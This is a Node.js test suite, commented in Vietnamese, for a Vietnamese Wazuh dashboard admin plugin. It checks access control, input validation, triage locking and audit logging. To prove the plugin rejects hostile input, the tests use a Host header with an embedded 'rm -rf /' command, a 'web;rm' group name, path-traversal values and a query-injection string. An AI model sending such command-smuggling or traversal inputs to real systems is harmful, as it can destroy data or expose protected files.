// Kiểm thử plugin VNCyberEye (vncybereye/: trang quản trị tiếng Việt trong Wazuh dashboard). Chạy: node --test tests/vncybereye/vncybereye.test.js
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs'), path = require('node:path');
const { execFileSync } = require('node:child_process');
const VI = require('../../vncybereye/public/vi.js');
const M = require('./osd-mock.js');

// ---------- vi.js ----------
test('mức độ: ranh giới khớp truy vấn tổng quan (3–6 / 7–9 / 10–11 / 12+)', () => {
  const k = (l) => VI.severity(l).key;
  assert.deepEqual([0, 6, 7, 11, 12, 14, 15].map(k), ['low', 'low', 'med', 'med', 'high', 'high', 'crit']);
  const src = fs.readFileSync(path.join(__dirname, '../../vncybereye/server/api.js'), 'utf8');
  assert.match(src, /key: 'thap', from: 0, to: 7 \}, \{ key: 'tb', from: 7, to: 12 \}, \{ key: 'cao', from: 12, to: 15 \}, \{ key: 'nghiem', from: 15 \}/);
  // …và khớp thang của chính Wazuh dashboard (bundle đã vá): hai giao diện phải cùng một con số
  const wz = fs.readFileSync(path.join(__dirname, '../../i18n/bundles/wazuh/wazuh.chunk.2.js'), 'utf8');
  assert.match(wz, /low:\{[^}]*minRuleLevel:0,maxRuleLevel:6\}.*medium:\{[^}]*minRuleLevel:7,maxRuleLevel:11\}.*high:\{[^}]*minRuleLevel:12,maxRuleLevel:14\}.*critical:\{[^}]*minRuleLevel:15,/s);
});

test('đủ 14 giai đoạn MITRE ATT&CK Enterprise đã Việt hoá', () => {
  const all = ['Reconnaissance', 'Resource Development', 'Initial Access', 'Execution', 'Persistence', 'Privilege Escalation', 'Defense Evasion',
    'Credential Access', 'Discovery', 'Lateral Movement', 'Collection', 'Command and Control', 'Exfiltration', 'Impact'];
  for (const t of all) assert.notEqual(VI.tactic(t), t, t);
});

test('mọi kỹ thuật MITRE dùng trong luật VNCyberEye/AI đều có tên tiếng Việt', () => {
  const ids = new Set();
  for (const f of ['wazuh/vncybereye_rules.xml', 'ai-guard/wazuh/cybereye_aiguard_rules.xml'])
    for (const m of fs.readFileSync(path.join(__dirname, '../..', f), 'utf8').matchAll(/<id>(T[\d.]+)<\/id>/g)) ids.add(m[1]);
  const missing = [...ids].filter(id => !VI.TECHNIQUES[id]);
  assert.deepEqual(missing, []);
});

test('hướng dẫn xử lý: đúng loại sự việc', () => {
  const a = (groups, level = 10, mitre) => ({ rule: { level, groups, description: '', mitre: mitre && { id: mitre } } });
  assert.match(VI.playbook(a(['authentication_success', 'vce_alert'], 13)).title, /đăng nhập được/);
  assert.match(VI.playbook(a(['authentication_failures'])).title, /dò mật khẩu/);
  assert.match(VI.playbook(a(['ai_usage', 'ai_blocked'])).title, /dịch vụ AI/);
  assert.match(VI.playbook(a(['web', 'attack'], 6, ['T1190'])).title, /ứng dụng web/);
  assert.match(VI.playbook(a(['ossec', 'syscheck'], 7)).title, /File quan trọng/);
  assert.match(VI.playbook(a(['zeek'], 3)).title, /Sự kiện ghi nhận/);
  for (const p of VI.PLAYBOOKS) assert.ok(p.todo.length >= 2 && p.what.length > 40, p.title);
});

test('kịch bản trong Hướng dẫn khớp mo-phong/kich-ban', () => {
  const files = fs.readdirSync(path.join(__dirname, '../../mo-phong/kich-ban')).map(f => f.slice(0, 2)).filter(x => /^\d\d$/.test(x)).sort();
  assert.deepEqual(VI.SCENARIOS.map(s => s[0]), files);
});


// ---------- máy chủ plugin: phân quyền, kiểm tra đầu vào ----------
const ADMIN = { user_name: 'admin', roles: ['all_access'], backend_roles: [] };
const VIEWER = { user_name: 'viewer', roles: ['readall'], backend_roles: ['soc_viewer'] };
function setup(who, { indexer, wazuh } = {}) {
  const idxLog = [];
  const routes = M.loadPlugin();
  const { ctx, calls } = M.context({
    indexer: async (method, p, body) => { idxLog.push({ method, p, body });
      if (p === '/_plugins/_security/authinfo') return { status: 200, body: who };
      return indexer ? indexer(method, p, body) : { status: 200, body: { hits: { total: { value: 0 }, hits: [] }, aggregations: {} } }; },
    wazuh: wazuh || (async (method, p) => (method === 'PUT' ? { status: 200, data: { data: { affected_items: ['003'], total_affected_items: 1 } } } : { status: 200, data: { data: { affected_items: [] } } })),
  });
  return { routes, ctx, calls, idxLog, call: (m, u, o) => M.call(routes, ctx, m, u, o) };
}

test('mọi route có kiểm tra đầu vào; lệnh thay đổi chỉ có: khởi động lại agent, xử lý cảnh báo, sửa quy tắc, cấu hình nhóm', () => {
  const routes = M.loadPlugin();
  assert.ok(routes.length >= 13);
  for (const r of routes) {
    assert.ok(r.path.startsWith('/api/vncybereye/'), r.path);
    assert.ok(r.validate && typeof r.validate === 'object', r.path + ' phải có validate (không để validate:false)');
  }
  assert.deepEqual(routes.filter(r => r.method !== 'GET').map(r => r.path), ['/api/vncybereye/agent/restart', '/api/vncybereye/triage', '/api/vncybereye/rules/file', '/api/vncybereye/group', '/api/vncybereye/settings', '/api/vncybereye/ai-policy', '/api/vncybereye/pack', '/api/vncybereye/ai-policy/draft']);
  assert.deepEqual(routes.find(r => r.method === 'POST' && r.path === '/api/vncybereye/rules/file').validate.body.p.content.o, { maxLength: 512 * 1024 });
  assert.deepEqual(routes.find(r => r.method === 'POST').validate.body.p.id.o, { maxLength: 8 });
  assert.deepEqual(routes.find(r => r.method === 'POST' && r.path === '/api/vncybereye/triage').validate.body.p.items.o, { minSize: 1, maxSize: 100 });
});

test('khởi động lại agent: chỉ quản trị viên, kiểm mã máy, dùng token của chính người đó, ghi nhật ký', async () => {
  const logs = []; const orig = console.log; console.log = (...a) => logs.push(a.join(' '));
  try {
    const v = setup(VIEWER);
    const den = await v.call('POST', '/api/vncybereye/agent/restart', { body: { id: '003' } });
    assert.equal(den.status, 403, 'tài khoản chỉ đọc bị từ chối'); assert.match(den.body.message, /Chỉ quản trị viên/);
    assert.equal(v.calls.wz.length, 0);
    const a = setup(ADMIN);
    for (const bad of ['000', '3', '003,004', '../x', 'abc', ''])
      assert.equal((await a.call('POST', '/api/vncybereye/agent/restart', { body: { id: bad } })).status, 400, bad);
    assert.equal(a.calls.wz.length, 0, 'mã sai → không gọi Wazuh');
    const ok = await a.call('POST', '/api/vncybereye/agent/restart', { headers: { cookie: 'wz-api=default; wz-token=tok-cua-admin' }, body: { id: '003' } });
    assert.equal(ok.status, 200);
    assert.deepEqual(a.calls.wz.map(c => [c.method, c.path, c.params, c.opts.token]), [['PUT', '/agents/restart', { agents_list: '003' }, 'tok-cua-admin']]);
    assert.equal(a.calls.internal, 0, 'không bao giờ dùng tài khoản nội bộ wazuh-wui');
    assert.ok(logs.some(l => /VNCyberEye AUDIT admin restart agent 003 200/.test(l)), 'có dòng nhật ký kiểm toán');
  } finally { console.log = orig; }
});

// indexer giả có lưu trạng thái xử lý (đủ để kiểm tra khoá lạc quan if_seq_no)
function triageIndexer({ conflictOnce = false } = {}) {
  const store = {}, writes = [];
  let conflict = conflictOnce;
  const fn = async (method, p, body) => {
    if (p === '/_mget') return { status: 200, body: { docs: body.docs.map(d => d._id === 'khong-co' ? { _id: d._id, found: false }
      : { _id: d._id, _index: d._index, found: true, _source: { timestamp: '2026-12-13T01:00:00Z', rule: { id: '5763', level: 10 }, agent: { name: 'SRV-SSH01' } } }) } };
    if (method === 'PUT' && p === '/vncybereye-xu-ly') return { status: 200, body: { acknowledged: true } };
    let m = /^\/vncybereye-xu-ly\/_doc\/([^?]+)(?:\?(.*))?$/.exec(p);
    if (m && method === 'GET') return store[m[1]] ? { status: 200, body: { _seq_no: store[m[1]].seq, _primary_term: 1, _source: store[m[1]].doc } } : { status: 404, body: {} };
    if (m && method === 'PUT') {
      const qs = new URLSearchParams(m[2]); writes.push({ id: m[1], qs: m[2], doc: body });
      if (conflict) { conflict = false; if (store[m[1]]) store[m[1]].seq++; return { status: 409, body: {} }; }
      if (qs.get('op_type') === 'create' ? store[m[1]] : (!store[m[1]] || +qs.get('if_seq_no') !== store[m[1]].seq)) return { status: 409, body: {} };
      store[m[1]] = { seq: store[m[1]] ? store[m[1]].seq + 1 : 0, doc: body }; return { status: 201, body: {} };
    }
    if (p === '/vncybereye-xu-ly/_search') return { status: 200, body: { hits: { hits: Object.entries(store).filter(([, v]) => v.doc.status !== 'moi').map(([k, v]) => ({ _id: k, _source: { status: v.doc.status } })) } } };
    if (p.startsWith('/vncybereye-xu-ly/_mget')) return body._source ? { status: 400, body: {} } : { status: 200, body: { docs: body.ids.map(id => store[id] ? { _id: id, found: true, _source: store[id].doc } : { _id: id, found: false }) } };
    if (p.endsWith('/_count')) return { status: 200, body: { count: 10 } };
    return { status: 200, body: { hits: { total: { value: 1 }, hits: [{ _id: 'a1', _index: 'wazuh-alerts-4.x-2026.12.13', sort: [1, 'a1'], _source: { rule: { level: 10, description: 'x' } } }] },
      aggregations: { dang: { doc_count: 1 }, dong: { doc_count: 2 } } } };
  };
  return { fn, store, writes };
}

test('xử lý cảnh báo: chỉ quản trị viên ghi, kiểm đầu vào, đóng phải có kết luận, khoá lạc quan, nhật ký kiểm toán', async () => {
  const logs = []; const orig = console.log; console.log = (...a) => logs.push(a.join(' '));
  try {
    const one = [{ id: 'a1', index: 'wazuh-alerts-4.x-2026.12.13' }];
    const v = setup(VIEWER, { indexer: triageIndexer().fn });
    const den = await v.call('POST', '/api/vncybereye/triage', { body: { items: one, status: 'dang' } });
    assert.equal(den.status, 403); assert.match(den.body.message, /Chỉ quản trị viên/);
    assert.ok(!v.idxLog.some(x => x.method === 'PUT'), 'người xem: không ghi gì');
    const t = triageIndexer(), a = setup(ADMIN, { indexer: t.fn });
    const bad = [
      { items: [], status: 'dang' }, { items: Array(101).fill(one[0]), status: 'dang' }, { items: [{ id: '../x', index: one[0].index }], status: 'dang' },
      { items: [{ id: 'a1', index: '.opendistro_security' }], status: 'dang' }, { items: one, status: 'xoa' }, { items: one, status: 'dong' },
      { items: one, status: 'dong', conclusion: 'khac' }, { items: one, assign: 'viewer' }, { items: one, note: 'x'.repeat(2001) }, { items: one }, { items: one, note: '   ' },
      { items: one, status: 'dang', script: 'ctx._source' },
    ];
    for (const b of bad) assert.equal((await a.call('POST', '/api/vncybereye/triage', { body: b })).status, 400, JSON.stringify(b).slice(0, 80));
    assert.equal(t.writes.length, 0, 'đầu vào sai → không ghi');
    // nhận xử lý → đóng (báo nhầm, có ghi chú): mỗi lần ghi mang if_seq_no của bản vừa đọc
    assert.equal((await a.call('POST', '/api/vncybereye/triage', { body: { items: one, status: 'dang', assign: 'me' } })).status, 200);
    assert.match(t.writes[0].qs, /op_type=create/);
    const r = await a.call('POST', '/api/vncybereye/triage', { body: { items: one, status: 'dong', conclusion: 'nham', note: 'Máy quét nội bộ của phòng IT' } });
    assert.deepEqual([r.status, r.body.updated], [200, 1]);
    assert.match(t.writes[1].qs, /if_seq_no=0&if_primary_term=1/);
    const d = t.store.a1.doc;
    assert.deepEqual([d.status, d.conclusion, d.assignee, d.updated_by, d.rule_id, d.agent], ['dong', 'nham', 'admin', 'admin', '5763', 'SRV-SSH01']);
    assert.deepEqual(d.history.map(h => [h.by, h.status, h.conclusion, h.assignee, h.note]),
      [['admin', 'dang', undefined, 'admin', undefined], ['admin', 'dong', 'nham', undefined, 'Máy quét nội bộ của phòng IT']]);
    // mở lại → xoá kết luận
    await a.call('POST', '/api/vncybereye/triage', { body: { items: one, status: 'moi' } });
    assert.deepEqual([t.store.a1.doc.status, t.store.a1.doc.conclusion], ['moi', null]);
    // người khác vừa sửa (409) → đọc lại và ghi lại, không ghi đè mù
    const c = triageIndexer({ conflictOnce: true }), ac = setup(ADMIN, { indexer: c.fn });
    assert.equal((await ac.call('POST', '/api/vncybereye/triage', { body: { items: one, note: 'đã gọi chủ máy' } })).status, 200);
    assert.equal(c.writes.length, 2);
    // cảnh báo không tồn tại / không đọc được → không tạo bản ghi rác
    const n = await a.call('POST', '/api/vncybereye/triage', { body: { items: [{ id: 'khong-co', index: one[0].index }], status: 'dang' } });
    assert.equal(n.status, 404); assert.ok(!t.store['khong-co']);
    assert.ok(logs.some(l => /VNCyberEye AUDIT admin triage 1 status=dong conclusion=nham assign=- note=28 ok=1/.test(l)), logs.join('\n'));
    assert.ok(!logs.some(l => /phòng IT/.test(l)), 'nhật ký không chép nội dung ghi chú');
    // người xem vẫn xem được trạng thái + nhật ký
    const g = await setup(VIEWER, { indexer: t.fn }).call('GET', '/api/vncybereye/triage?id=a1');
    assert.deepEqual([g.status, g.body.status, g.body.history.length, g.body.admin], [200, 'moi', 3, false]);
    assert.equal((await setup(VIEWER, { indexer: t.fn }).call('GET', '/api/vncybereye/triage?id=..%2Fx')).status, 400);
  } finally { console.log = orig; }
});

test('hàng đợi: lọc theo trạng thái bằng post_filter (đếm đủ 3 trạng thái trên cùng bộ lọc), gắn trạng thái vào từng dòng', async () => {
  const t = triageIndexer(); t.store.a1 = { seq: 0, doc: { status: 'dang', assignee: 'admin' } }; t.store.a9 = { seq: 0, doc: { status: 'dong', conclusion: 'that' } };
  const v = setup(VIEWER, { indexer: t.fn });
  const r = await v.call('GET', '/api/vncybereye/alerts?st=moi&min=7');
  const q = v.idxLog.find(x => x.p === '/wazuh-alerts-4.x-*/_search').body;
  assert.deepEqual(q.post_filter, { bool: { must_not: [{ ids: { values: ['a1', 'a9'] } }] } });
  assert.deepEqual(q.aggs.dang.filter, { ids: { values: ['a1'] } });
  assert.deepEqual(r.body.counts, { all: 10, dang: 1, dong: 2, moi: 7 });
  assert.deepEqual(r.body.items[0].xl, { status: 'dang', assignee: 'admin' });
  await v.call('GET', '/api/vncybereye/alerts?st=dong');
  assert.deepEqual(v.idxLog.filter(x => x.p === '/wazuh-alerts-4.x-*/_search').pop().body.post_filter, { ids: { values: ['a9'] } });
  // không đọc được nơi lưu trạng thái (thiếu quyền) → danh sách vẫn hiện, báo xl:false
  const f = setup(VIEWER, { indexer: async (m, p, b) => (p.startsWith('/vncybereye-xu-ly') ? { status: 403, body: {} } : t.fn(m, p, b)) });
  const r2 = await f.call('GET', '/api/vncybereye/alerts');
  assert.deepEqual([r2.status, r2.body.xl, r2.body.items[0].xl.status], [200, false, 'moi']);
});

test('Wazuh API: chưa có token → xin token run_as cho đúng người đang đăng nhập (không dùng tài khoản chung)', async () => {
  const a = setup(VIEWER);
  await a.call('GET', '/api/vncybereye/enroll');
  assert.deepEqual(a.calls.authenticate, ['default']);
  assert.ok(a.calls.wz.every(c => c.opts.token === 'tok-run-as' && c.opts.apiHostID === 'default'));
  assert.equal(a.calls.internal, 0);
});

test('truy vấn chỉ dựng từ tham số đã kiểm tra; 403 của indexer → báo không có quyền', async () => {
  const a = setup(VIEWER);
  await a.call('GET', '/api/vncybereye/alerts?q=' + encodeURIComponent('x" OR *:*') + '&min=15&max=15');
  const q = a.idxLog.pop().body;
  assert.equal(q.query.bool.must[0].simple_query_string.query, 'x" OR *:*');
  assert.deepEqual(q.query.bool.filter[1], { range: { 'rule.level': { gte: 15, lte: 15 } } });
  for (const index of ['.opendistro_security', 'wazuh-alerts-4.x-*', '../_cluster'])
    assert.equal((await a.call('GET', `/api/vncybereye/alert?id=1&index=${encodeURIComponent(index)}`)).status, 400, index);
  assert.equal((await a.call('GET', '/api/vncybereye/agent?id=..%2Fx')).status, 400);
  assert.equal((await a.call('GET', '/api/vncybereye/sca/checks?agent=003&policy=..%2F..%2Fx')).status, 400);
  const f = setup(VIEWER, { indexer: async () => ({ status: 403, body: {} }) });
  const r = await f.call('GET', '/api/vncybereye/vulns');
  assert.equal(r.status, 403); assert.match(r.body.message, /không có quyền/);
  const m = await f.call('GET', '/api/vncybereye/me');
  assert.deepEqual([m.status, m.body.admin], [200, false]);
});

test('Tổng quan: kỳ này + kỳ trước cùng độ dài trong một truy vấn; xu hướng chia theo mức; bỏ đuôi tiếng Anh của bản luật cũ', async () => {
  const sevB = (t, m, c, n) => ({ buckets: [{ key: 'thap', doc_count: t }, { key: 'tb', doc_count: m }, { key: 'cao', doc_count: c }, { key: 'nghiem', doc_count: n }] });
  const o = setup(VIEWER, { indexer: async (m, p) => (p.startsWith('/vncybereye-xu-ly') ? { status: 404, body: {} } : { status: 200, body: { hits: { total: { value: 0 }, hits: [] }, aggregations: {
    prev: { doc_count: 10, sev: sevB(8, 1, 1, 0) },
    cur: { doc_count: 20, sev: sevB(10, 5, 4, 1), time: { buckets: [{ key: 1, doc_count: 20, sev: sevB(10, 5, 4, 1) }] },
      rules: { buckets: [{ key: '40112', doc_count: 3, maxlv: { value: 12 }, last: { value: 5 }, hosts: { value: 2 },
        d: { hits: { hits: [{ _source: { rule: { level: 12, description: 'Nhiều lần xác thực thất bại rồi THÀNH CÔNG - nghi bị dò trúng mật khẩu.by a success.' }, agent: { name: 'WEB01' } } }] } } }] },
      agents: { buckets: [] }, src: { buckets: [] }, tactic: { buckets: [{ key: 'Impact', doc_count: 2, maxlv: { value: 12 } }] }, ai: { doc_count: 0, blocked: { doc_count: 0 } } } } } }) });
  const r = await o.call('GET', '/api/vncybereye/overview?h=6');
  const q = o.idxLog.pop().body;
  assert.deepEqual(q.query.bool.filter[0], { range: { timestamp: { gte: 'now-12h' } } }, 'lấy đủ 2 kỳ');
  assert.deepEqual(q.aggs.prev.filter, { range: { timestamp: { lt: 'now-6h' } } });
  assert.deepEqual(q.aggs.cur.filter, { range: { timestamp: { gte: 'now-6h' } } });
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.total, r.body.prev.total, r.body.prev.sev.cao, r.body.sev.nghiem], [20, 10, 1, 1]);
  assert.deepEqual(r.body.time[0], [1, 20, 5, [10, 5, 4, 1]], '[thời điểm, tổng, Cao trở lên, theo mức]');
  assert.equal(r.body.rules[0].desc, 'Nhiều lần xác thực thất bại rồi THÀNH CÔNG - nghi bị dò trúng mật khẩu.');
  assert.deepEqual([r.body.rules[0].hosts, r.body.rules[0].agent, r.body.tactics[0].level], [2, 'WEB01', 12]);
  await o.call('GET', '/api/vncybereye/alerts?tactic=' + encodeURIComponent('Credential Access'));
  assert.ok(o.idxLog.pop().body.query.bool.filter.some(f => f.term && f.term['rule.mitre.tactic'] === 'Credential Access'), 'lọc theo giai đoạn ATT&CK');
});

test('Thêm máy: địa chỉ máy chủ chỉ gồm chữ, số, . _ - (không chèn được lệnh)', async () => {
  const a = setup(VIEWER);
  const r = await a.call('GET', '/api/vncybereye/enroll', { headers: { host: "soc.vn';rm -rf /;'" } });
  assert.match(r.body.manager, /^[\w.-]+$/);
});

test('bản dựng target/public khớp nguồn; CSS chỉ áp trong .vce (không đè giao diện Wazuh)', () => {
  execFileSync('python3', [path.join(__dirname, '../../vncybereye/build.py'), '--check']);
  const css = fs.readFileSync(path.join(__dirname, '../../vncybereye/target/public/vce.css'), 'utf8').replace(/\/\*.*?\*\//gs, '');
  const sels = [...css.replace(/@media[^{]*\{/g, '').matchAll(/([^{}]+)\{[^{}]*\}/g)].flatMap(m => m[1].split(',')).map(s => s.trim()).filter(Boolean);
  assert.ok(sels.length > 100);
  assert.deepEqual(sels.filter(s => !s.startsWith('.vce')), []);
  const js = fs.readFileSync(path.join(__dirname, '../../vncybereye/public/app.js'), 'utf8');
  assert.doesNotMatch(js, /\.(innerHTML|outerHTML)\s*=|insertAdjacentHTML|document\.write|eval\(|new Function/);
  const man = JSON.parse(fs.readFileSync(path.join(__dirname, '../../vncybereye/opensearch_dashboards.json'), 'utf8'));
  const img = /wazuh\/wazuh-dashboard:([\d.]+)/.exec(fs.readFileSync(path.join(__dirname, '../../compose.yml'), 'utf8'))[1];
  assert.equal(img, '4.14.11', 'đổi phiên bản Wazuh → kiểm tra lại opensearchDashboardsVersion của plugin');
  assert.equal(man.opensearchDashboardsVersion, '2.19.7');
});

// Wazuh giả cho phần thiết lập: GET ?raw=true trả nội dung cũ; PUT tệp trả kết quả (ok hoặc lỗi kiểm tra)
function cfgWazuh({ reject = false } = {}) {
  return async (method, p, params = {}, tok, data = {}) => {
    const body = data.body;
    if (method === 'GET' && /\/files\//.test(p)) return { status: 200, data: '<group name="local,"></group>' };
    if (method === 'PUT' && p.startsWith('/rules/files/')) return { status: 200, data: reject
      ? { error: 1, data: { total_failed_items: 1, failed_items: [{ error: { code: 1113, message: 'XML syntax error' } }] } }
      : { error: 0, data: { total_failed_items: 0, affected_items: ['etc/rules/local_rules.xml'] } } };
    if (method === 'PUT' && p === '/manager/analysisd/reload') return { status: 200, data: { error: 0, data: { total_failed_items: 0 } } };
    // như Wazuh 4.14 thật: tệp nhóm chỉ đọc (405); ghi agent.conf qua /groups/{g}/configuration, XML sai → 400 mã 1113
    if (method === 'PUT' && /^\/groups\/[^/]+\/files\//.test(p)) return { status: 405, data: { title: 'Method Not Allowed' } };
    if (method === 'PUT' && /^\/groups\/[^/]+\/configuration$/.test(p)) return /<\/agent_config>\s*$/.test(String(body))
      ? { status: 200, data: { error: 0, message: 'Agent configuration was successfully updated' } } : { status: 400, data: { title: 'Bad Request', detail: 'XML syntax error', error: 1113 } };
    if (p === '/agents/group') { if (!params.group_id) throw new Error('thiếu group_id = gỡ khỏi MỌI nhóm'); const ids = params.agents_list.split(',');
      return { status: 200, data: { error: 0, data: { affected_items: ids.filter(i => i !== '009' && i !== '003'),
        failed_items: [].concat(ids.includes('009') ? [{ error: { code: 1701, message: 'Agent does not exist' }, id: ['009'] }] : [], ids.includes('003') && method === 'PUT' ? [{ error: { code: 1751, message: 'Agent already belongs to specified group' }, id: ['003'] }] : []) } } }; }
    if (method === 'DELETE' && p === '/groups') return { status: 200, data: { error: 0, data: { total_affected_items: 1, affected_items: ['web'] } } };
    return { status: 200, data: { error: 0, data: { affected_items: [], total_affected_items: 0 } } };
  };
}
test('sửa quy tắc: chỉ quản trị viên, chỉ local_rules.xml (tệp còn lại nằm trong mã nguồn), gửi XML nguyên dạng, nạp lại analysisd, lưu lịch sử, nhật ký kiểm toán', async () => {
  const logs = []; const orig = console.log; console.log = (...a) => logs.push(a.join(' '));
  const NEW = '<group name="local,"><rule id="100900" level="10"><if_sid>5716</if_sid><description>thử</description></rule></group>';
  try {
    const v = setup(VIEWER, { wazuh: cfgWazuh() });
    const den = await v.call('POST', '/api/vncybereye/rules/file', { body: { name: 'local_rules.xml', content: NEW } });
    assert.equal(den.status, 403); assert.match(den.body.message, /Chỉ quản trị viên/); assert.equal(v.calls.wz.length, 0);
    const a = setup(ADMIN, { wazuh: cfgWazuh(), indexer: async (m, p) => (p.startsWith('/vncybereye-cau-hinh') ? { status: m === 'PUT' ? 200 : 201, body: {} } : { status: 200, body: {} }) });
    const src = await a.call('POST', '/api/vncybereye/rules/file', { body: { name: 'vncybereye_rules.xml', content: NEW } });
    assert.equal(src.status, 400); assert.match(src.body.message, /quản lý trong mã nguồn/);
    assert.equal((await a.call('POST', '/api/vncybereye/rules/file', { body: { name: '../ossec.conf', content: NEW } })).status, 400);
    assert.equal(a.calls.wz.length, 0, 'tệp không được phép → không gọi Wazuh');
    const ok = await a.call('POST', '/api/vncybereye/rules/file', { headers: { cookie: 'wz-api=default; wz-token=tok-cua-admin' }, body: { name: 'local_rules.xml', content: NEW } });
    assert.equal(ok.status, 200); assert.equal(ok.body.reloaded, true); assert.equal(ok.body.logged, true);
    const put = a.calls.wz.find(c => c.method === 'PUT' && c.path === '/rules/files/local_rules.xml');
    assert.deepEqual(put.params, { overwrite: 'true', relative_dirname: 'etc/rules' });
    assert.equal(put.body, NEW); assert.deepEqual(put.headers, { 'content-type': 'application/octet-stream' });
    assert.equal(put.opts.token, 'tok-cua-admin'); assert.equal(a.calls.internal, 0);
    assert.ok(a.calls.wz.some(c => c.method === 'PUT' && c.path === '/manager/analysisd/reload'), 'nạp lại quy tắc, không khởi động lại manager');
    const hist = a.idxLog.find(x => x.method === 'POST' && x.p.startsWith('/vncybereye-cau-hinh/_doc'));
    assert.equal(hist.body.after, NEW); assert.match(hist.body.before, /<group/); assert.equal(hist.body.user, 'admin');
    assert.ok(logs.some(l => /VNCyberEye AUDIT admin rule-file local_rules.xml bytes=\d+ saved=true/.test(l)));
    assert.ok(!logs.some(l => l.includes('100900')), 'không ghi nội dung tệp vào nhật ký');
    // Wazuh từ chối (XML/logtest lỗi) → báo lỗi, không nạp lại, không ghi lịch sử
    const b = setup(ADMIN, { wazuh: cfgWazuh({ reject: true }) });
    const bad = await b.call('POST', '/api/vncybereye/rules/file', { body: { name: 'local_rules.xml', content: '<group' } });
    assert.equal(bad.status, 400); assert.match(bad.body.message, /bản cũ được giữ nguyên\): XML syntax error/);
    assert.ok(!b.calls.wz.some(c => c.path === '/manager/analysisd/reload'));
    assert.ok(!b.idxLog.some(x => x.p.startsWith('/vncybereye-cau-hinh')));
  } finally { console.log = orig; }
});
test('cấu hình nhóm: nhóm default nằm trong mã nguồn (không sửa/gỡ máy), tên nhóm chặt, agent.conf gửi nguyên dạng', async () => {
  const a = setup(ADMIN, { wazuh: cfgWazuh(), indexer: async () => ({ status: 201, body: {} }) });
  const def = await a.call('POST', '/api/vncybereye/group', { body: { name: 'default', content: '<agent_config/>' } });
  assert.equal(def.status, 400); assert.match(def.body.message, /quản lý trong mã nguồn/);
  assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: 'default', agent: '003', member: false } })).status, 400);
  for (const bad of ['..', '../x', 'a b', 'web;rm', 'x'.repeat(65)])
    assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: bad, content: '<agent_config/>' } })).status, 400, bad);
  assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: 'web', agent: '000', member: true } })).status, 400, 'không đụng manager 000');
  assert.equal(a.calls.wz.length, 0);
  const ok = await a.call('POST', '/api/vncybereye/group', { body: { name: 'web', content: '<agent_config><localfile><location>/var/log/nginx/access.log</location><log_format>syslog</log_format></localfile></agent_config>' } });
  assert.equal(ok.status, 200);
  const put = a.calls.wz.find(c => c.method === 'PUT');
  assert.equal(put.path, '/groups/web/configuration'); assert.deepEqual(put.headers, { 'content-type': 'application/xml' });
  const v = setup(VIEWER, { wazuh: cfgWazuh() });
  assert.equal((await v.call('POST', '/api/vncybereye/group', { body: { name: 'web', create: true } })).status, 403);
  assert.equal(v.calls.wz.length, 0);
});

test('xoá nhóm: chỉ quản trị viên, không xoá default, chặn từ khoá "all" (= mọi nhóm), lưu cấu hình vào lịch sử TRƯỚC khi xoá', async () => {
  const logs = []; const orig = console.log; console.log = (...a) => logs.push(a.join(' '));
  try {
    const v = setup(VIEWER, { wazuh: cfgWazuh() });
    assert.equal((await v.call('POST', '/api/vncybereye/group', { body: { name: 'web', remove: true } })).status, 403);
    assert.equal(v.calls.wz.length, 0);
    // không lưu được lịch sử → không xoá
    const f = setup(ADMIN, { wazuh: cfgWazuh(), indexer: async () => ({ status: 500, body: {} }) });
    const nf = await f.call('POST', '/api/vncybereye/group', { body: { name: 'web', remove: true } });
    assert.equal(nf.status, 502); assert.ok(!f.calls.wz.some(c => c.method === 'DELETE'), 'chưa có bản sao → không gọi xoá');
    const a = setup(ADMIN, { wazuh: cfgWazuh(), indexer: async (m) => ({ status: m === 'PUT' ? 200 : 201, body: {} }) });
    for (const bad of ['default', 'all', 'ALL', '..'])
      assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: bad, remove: true } })).status, 400, bad);
    assert.equal((await a.call('POST', '/api/vncybereye/group', { body: { name: 'all', create: true } })).status, 400, 'không tạo nhóm tên all');
    assert.equal(a.calls.wz.length, 0);
    const ok = await a.call('POST', '/api/vncybereye/group', { body: { name: 'web', remove: true } });
    assert.equal(ok.status, 200);
    const del = a.calls.wz.find(c => c.method === 'DELETE');
    assert.equal(del.path, '/groups'); assert.deepEqual(del.params, { groups_list: 'web' });
    const iHist = a.idxLog.findIndex(x => x.method === 'POST' && x.p.startsWith('/vncybereye-cau-hinh/_doc'));
    assert.ok(iHist >= 0 && /<group/.test(a.idxLog[iHist].body.before) && a.idxLog[iHist].body.after === '', 'lưu bản cũ vào lịch sử');
    assert.ok(a.calls.wz.indexOf(del) > a.calls.wz.findIndex(c => c.method === 'GET'), 'đọc cấu hình trước khi xoá');
    assert.ok(logs.some(l => /VNCyberEye AUDIT admin group web delete ok=true/.test(l)));
  } finally { console.log = orig; }
});

// ---------- Nhật ký hoạt động người dùng ----------
const { makeAudit, classify, clientIp } = require('../../vncybereye/server/audit.js');
const os = require('node:os');
const readAudit = (dir, f = 'audit.json') => fs.readFileSync(path.join(dir, f), 'utf8').trim().split('\n').filter(Boolean).map(l => JSON.parse(l).vce_audit);

test('nhật ký hoạt động: phân loại đúng thao tác của trang VNCyberEye lẫn trang Wazuh gốc; bỏ tài nguyên tĩnh', () => {
  const c = (m, p, q, inner) => { const x = classify(m, p, q || {}, inner); return x && [x.kind, x.action, x.target]; };
  for (const p of ['/4141102807/bundles/plugin/vncybereye/vncybereye.plugin.js', '/ui/favicons/favicon.ico', '/api/status', '/translations/vi-VN.json', '/api/core/capabilities'])
    assert.equal(classify('GET', p, {}), null, p);
  assert.deepEqual(c('POST', '/api/vncybereye/rules/file'), ['bao_mat', 'Sửa tệp quy tắc phát hiện', '']);
  assert.deepEqual(c('GET', '/api/vncybereye/rules/file', { name: 'local_rules.xml' }), ['xem', 'Xem tệp quy tắc', 'name=local_rules.xml']);
  assert.deepEqual(c('POST', '/api/vncybereye/triage').slice(0, 2), ['thay_doi', 'Cập nhật xử lý cảnh báo']);
  assert.deepEqual(c('POST', '/api/vncybereye/chua-co'), ['thay_doi', 'VNCyberEye: chua-co', undefined].slice(0, 2).concat([undefined]));
  // Wazuh gốc gọi Wazuh API qua POST /api/request: phân loại theo phương thức THẬT trong thân
  assert.deepEqual(c('POST', '/api/request', {}, { method: 'GET', path: '/agents' }), ['xem', 'Xem qua Wazuh API (trang Wazuh gốc)', 'GET /agents']);
